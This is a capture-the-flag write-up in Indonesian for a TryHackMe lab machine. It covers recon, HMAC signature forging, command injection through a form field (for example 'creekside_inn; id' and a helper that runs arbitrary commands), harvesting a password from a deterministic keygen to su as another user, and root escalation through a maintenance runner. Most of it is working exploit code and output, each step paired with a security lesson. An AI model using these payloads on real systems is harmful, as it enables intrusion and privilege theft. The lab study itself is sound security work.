# TryHackMe Writeup — Cypher Creek: Open All Night

**Kategori:** Boot 2 Root
**Difficulty:** Easy
**Points:** 30
**Flags:** 5

---

## 📖 Ringkasan Cerita

Sebuah kota kecil bernama Cypher Creek telah dikunci filenya selama lima tahun oleh "Bandit Yeti". Satu-satunya cara mendapatkan kembali file adalah dengan mengalahkan game di ransom portal milik Yeti — sebuah game yang didesain agar **tidak mungkin dimenangkan**. Tujuan room ini: menemukan 5 flag berformat `THM{...}` dengan cara "curang" (tidak bermain game secara jujur), lalu berakhir dengan akses root ke mesin target.

---

## 🔍 1. Reconnaissance

### Scan Port

```bash
nmap -sC -sV -oN initial_scan.txt <TARGET_IP>
```

**Hasil:**

| Port | Service | Versi |
|------|---------|-------|
| 22   | SSH     | OpenSSH 9.6p1 (Ubuntu) |
| 31337| HTTP (Werkzeug/Flask) | Python 3.12.3 |

Port 31337 ternyata adalah web server Flask yang menghosting **"Yeti's Ransom Portal"** — sesuai cerita di deskripsi room.

---

## 🚩 Flag 1 — `never_trust_a_client_side_scoreboard`

### Analisis Web App

Membuka halaman utama di `http://<TARGET_IP>:31337` menampilkan sebuah mini-game: klik sprite Yeti yang muncul acak di grid 3x3 sebelum menghilang. Setiap ronde, waktu yang diberikan semakin singkat (`windowMs = 1000 * 0.75^(round-1)`), membuat game ini **secara desain mustahil dimenangkan** (window waktu makin mendekati 10ms).

### Celah yang Ditemukan

Melihat source `/static/game.js`, ditemukan:

```javascript
const SCORE_SECRET = "yeti-loves-round-numbers";
```

**Masalah fundamental:** secret untuk menghitung HMAC-SHA256 signature skor ditaruh langsung di kode **client-side (JavaScript)**. Browser mengirim skor akhir + signature HMAC ke endpoint `/api/score`, lalu server memverifikasi signature itu. Karena secret bisa dibaca siapa saja lewat "View Page Source", kita tidak perlu bermain game sama sekali — tinggal forge signature untuk skor berapa pun.

### Server-side Logic (dari `app.py`, ditemukan belakangan)

```python
SCORE_SECRET = "yeti-loves-round-numbers"
WIN_SCORE = 50

@app.route("/api/score", methods=["POST"])
def api_score():
    ...
    expected = hmac.new(SCORE_SECRET.encode(), str(score).encode(), hashlib.sha256).hexdigest()
    if not hmac.compare_digest(expected, sig):
        return jsonify({"ok": False, "error": "signature invalid"}), 403
    if score >= WIN_SCORE:
        session["won"] = True
        return jsonify({"ok": True, "won": True, ...})
```

### Eksploitasi

```python
import hmac, hashlib, requests

secret = "yeti-loves-round-numbers"
score = "999"
sig = hmac.new(secret.encode(), score.encode(), hashlib.sha256).hexdigest()

s = requests.Session()
res = s.post(
    "http://<TARGET_IP>:31337/api/score",
    json={"score": int(score), "sig": sig}
)
print(res.json())
# {'ok': True, 'won': True, 'message': "That's... not supposed to happen."}
```

Dengan memakai `requests.Session()`, cookie `session` (yang menyimpan status `won: True`) ikut tersimpan dan terbawa ke request selanjutnya.

### Mengakses `/vault`

```python
vault = s.get("http://<TARGET_IP>:31337/vault")
print(vault.text)
```

Halaman `/vault` berhasil diakses dan menampilkan:

```
THM{never_trust_a_client_side_scoreboard}
```

**Pelajaran:** jangan pernah menaruh secret/kunci kriptografi di kode client-side. Signature hanya membuktikan kepemilikan kunci — kalau kuncinya bocor ke client, verifikasi jadi tidak berguna.

---

## 🚩 Flag 2 — `the_stream_gives_up_its_files`

### Analisis Fitur "File Recovery"

Halaman `/vault` memiliki form untuk memulihkan file berdasarkan nama "household". Melihat `/static/vault.js`:

```javascript
const res = await fetch("/api/recover", {
  method: "POST",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: "household=" + encodeURIComponent(household),
});
```

### Celah: Command Injection

Dari `app.py`:

```python
@app.route("/api/recover", methods=["POST"])
def api_recover():
    if not session.get("won"):
        return jsonify({"error": "not authorized"}), 403
    household = request.form.get("household", "")
    # Deliberately vulnerable: household name dikonkatenasi langsung
    # ke dalam shell command.
    cmd = "/opt/cypher-stream/recover.sh " + household
    out = subprocess.check_output(cmd, shell=True, ...)
```

Input `household` dimasukkan mentah-mentah ke `subprocess` dengan `shell=True` — tanpa sanitasi. Ini classic **OS command injection**.

### Pembuktian (PoC)

```python
r = s.post("http://<TARGET_IP>:31337/api/recover",
           data={"household": "creekside_inn; id"})
print(r.json())
# output: "...uid=1001(relay) gid=1001(relay) groups=1001(relay)\n"
```

Payload `household; <command>` terbukti berhasil mengeksekusi command tambahan sebagai user **`relay`** (uid=1001).

### Helper Function untuk Eksekusi Command

```python
def run(cmd):
    payload = f"creekside_inn; {cmd}"
    r = s.post("http://<TARGET_IP>:31337/api/recover", data={"household": payload})
    print(r.json().get("output", r.text))
```

### Menemukan Flag

```python
run("cat /home/relay/user.txt")
# THM{the_stream_gives_up_its_files}
```

File `user.txt` ada di home directory `relay`, bisa dibaca karena kita sudah menjadi owner-nya (`relay`).

**Pelajaran:** jangan pernah menggabungkan input user langsung ke dalam shell command. Gunakan `subprocess` dengan daftar argumen (bukan string + `shell=True`), atau lakukan validasi/whitelist input secara ketat.

---

## 🚩 Flag 3 — `the_key_was_hiding_in_the_comments`

### Enumerasi Filesystem

```python
run("find / -iname '*flag*' 2>/dev/null || true")
```

(Catatan: perlu menambahkan `|| true` karena `find` mengembalikan exit code non-zero ketika menemui direktori "Permission denied", yang menyebabkan `subprocess.check_output()` di server melempar exception.)

Dari hasil pencarian, ditemukan file menarik:

```
/opt/cypher-stream/flag_enum.txt
```

```python
run("cat /opt/cypher-stream/flag_enum.txt")
# THM{the_key_was_hiding_in_the_comments}
```

### Membaca Source Code Aplikasi

```python
run("cat app.py")
```

Isi `app.py` berhasil dibaca lengkap — termasuk komentar developer yang secara eksplisit menjelaskan bahwa `SCORE_SECRET` sengaja ditaruh di client (poin pembelajaran Flag 1), dan komentar yang menjelaskan command injection di `/api/recover` (poin pembelajaran Flag 2). Nama flag ini ("key was hiding in the comments") merujuk pada fakta bahwa kerentanan-kerentanan tadi sebenarnya sudah dijelaskan developer sendiri di dalam komentar kode.

---

## 🚩 Flag 4 — `same_recipe_every_time`

### Petunjuk dari `.bash_history`

```python
run("cat /home/relay/.bash_history")
```

Riwayat command menunjukkan aktivitas sebelumnya:

```
cd /opt/cypher-stream
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

Ini mengindikasikan ada script `keygen.py` yang menghasilkan password untuk login sebagai user `operator`.

### Analisis `keygen.py`

```python
run("cat /opt/cypher-stream/keygen.py")
```

```python
"""
Operator key rotation utility.
Regenerates the operator maintenance account's password whenever the
relay is re-imaged. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.
"""
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

**Celah:** password generation bersifat **deterministik** — hanya berdasarkan hostname (yang statis selama box tidak di-reimage) dan salt tetap yang hardcoded di source. Karena kita sudah punya akses baca ke file ini, kita tinggal menjalankannya langsung.

### Menjalankan Keygen & Login sebagai Operator

```python
run("cd /opt/cypher-stream && python3 keygen.py")
# Output: 88986b5ea2e6d9c5
```

```python
run("echo '88986b5ea2e6d9c5' | su operator -c 'whoami; id; cat /home/operator/operator.txt' 2>&1")
```

Berhasil login sebagai `operator` (uid=1002), dan membaca:

```python
run("echo '88986b5ea2e6d9c5' | su operator -c 'cat /home/operator/operator.txt' 2>&1")
# THM{same_recipe_every_time}
```

**Pelajaran:** password generation yang deterministik (bergantung pada informasi yang bisa ditebak/dibaca penyerang, seperti hostname + salt statis) bukanlah mekanisme keamanan yang valid — sekali formula/salt diketahui, password dapat direproduksi kapan saja ("same recipe every time").

---

## 🚩 Flag 5 — `the_yeti_trusted_too_soon` (Root)

### Analisis Jalur Privilege Escalation

Membaca `README` di home directory operator:

```
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

Dan file `/opt/cypher-stream/relay-maintenance-runner.py` (dimiliki **root**, dijalankan sebagai cron/daemon secara terus-menerus):

```python
TASKS_DIR = "/home/operator/maintenance"
OPERATOR_UID = pwd.getpwnam("operator").pw_uid

def process_once():
    for name in os.listdir(TASKS_DIR):
        path = os.path.join(TASKS_DIR, name)
        st = os.lstat(path)
        if not stat.S_ISREG(st.st_mode):
            continue
        if st.st_uid != OPERATOR_UID:
            continue
        subprocess.run(["/bin/bash", path], timeout=10)
        os.remove(path)
```

**Celah fatal:** script ini berjalan sebagai **root**, dan secara otomatis mengeksekusi **file apa pun** di `/home/operator/maintenance/` **selama file tersebut dimiliki oleh user `operator`** — tanpa validasi isi atau asal file. Karena kita sudah memiliki akses sebagai `operator`, kita bisa menaruh script arbitrary di sana dan membuatnya dieksekusi sebagai root.

### Eksploitasi

Membuat script payload sebagai operator:

```python
create_task = """echo '88986b5ea2e6d9c5' | su operator -c "cat > /home/operator/maintenance/task.sh << 'EOF'
#!/bin/bash
cat /root/root.txt > /tmp/root_flag.txt
chmod 644 /tmp/root_flag.txt
EOF
chmod +x /home/operator/maintenance/task.sh" 2>&1"""
run(create_task)
```

Menunggu beberapa detik (sesuai interval polling runner), lalu membaca hasilnya:

```python
run("sleep 5; cat /tmp/root_flag.txt 2>&1")
# THM{the_yeti_trusted_too_soon}
```

Memverifikasi bahwa script memang sudah dieksekusi dan dihapus otomatis oleh runner (sesuai desain `os.remove(path)`):

```python
run("echo '88986b5ea2e6d9c5' | su operator -c 'ls -la /home/operator/maintenance' 2>&1")
# folder kosong — task.sh sudah diproses dan dihapus
```

**Pelajaran:** automation/daemon yang berjalan dengan privilege lebih tinggi (root) tidak boleh mempercayai file hanya berdasarkan kepemilikan (ownership) tanpa memverifikasi isi, asal, atau melakukan sandboxing. Ini adalah pola privilege escalation klasik ("cron job yang bisa dikontrol attacker").

---

## 🏁 Ringkasan Seluruh Flag

| # | Flag | Teknik |
|---|------|--------|
| 1 | `THM{never_trust_a_client_side_scoreboard}` | Secret HMAC bocor di client-side JS → forge signature tanpa bermain game |
| 2 | `THM{the_stream_gives_up_its_files}` | OS command injection di parameter `household` pada `/api/recover` |
| 3 | `THM{the_key_was_hiding_in_the_comments}` | Enumerasi file + membaca source code (`app.py`) yang berisi penjelasan kerentanan di komentar |
| 4 | `THM{same_recipe_every_time}` | Reverse-engineering algoritma password generation deterministik (`keygen.py`) untuk privesc ke user `operator` |
| 5 | `THM{the_yeti_trusted_too_soon}` | Privilege escalation ke root via cron/daemon yang mengeksekusi file berdasarkan ownership tanpa validasi (`relay-maintenance-runner.py`) |

---

## 🧠 Pelajaran Keamanan Utama

1. **Jangan taruh secret kriptografi di client-side.** Signature/HMAC hanya membuktikan kepemilikan kunci — kalau client bisa membaca kuncinya, verifikasi itu tidak ada gunanya. Validasi skor/state penting harus dilakukan sepenuhnya di server.
2. **Jangan konkatenasi input user langsung ke shell command.** Gunakan `subprocess` dengan list argumen tanpa `shell=True`, atau validasi/whitelist input secara ketat.
3. **Hindari password generation yang deterministik dan dapat ditebak.** Formula yang hanya bergantung pada informasi statis/predictable (hostname + salt tetap) sama saja dengan hardcoded password begitu formulanya diketahui.
4. **Automation dengan privilege tinggi tidak boleh percaya pada metadata file (seperti ownership) semata.** Selalu verifikasi isi, asal, dan konteks file sebelum mengeksekusinya — terutama jika automation tersebut berjalan sebagai root/service account dengan privilege lebih tinggi dari yang men-trigger-nya.

---

## 🛠️ Tools yang Digunakan

- `nmap` — port scanning & service enumeration
- Browser DevTools (View Source, Network tab) — analisis client-side JS
- Python (`requests`, `hmac`, `hashlib`) — forge signature & automasi eksploitasi
- Command injection manual via parameter HTTP
- `su` — privilege escalation lateral ke user lain
- Analisis source code Python untuk menemukan logic flaw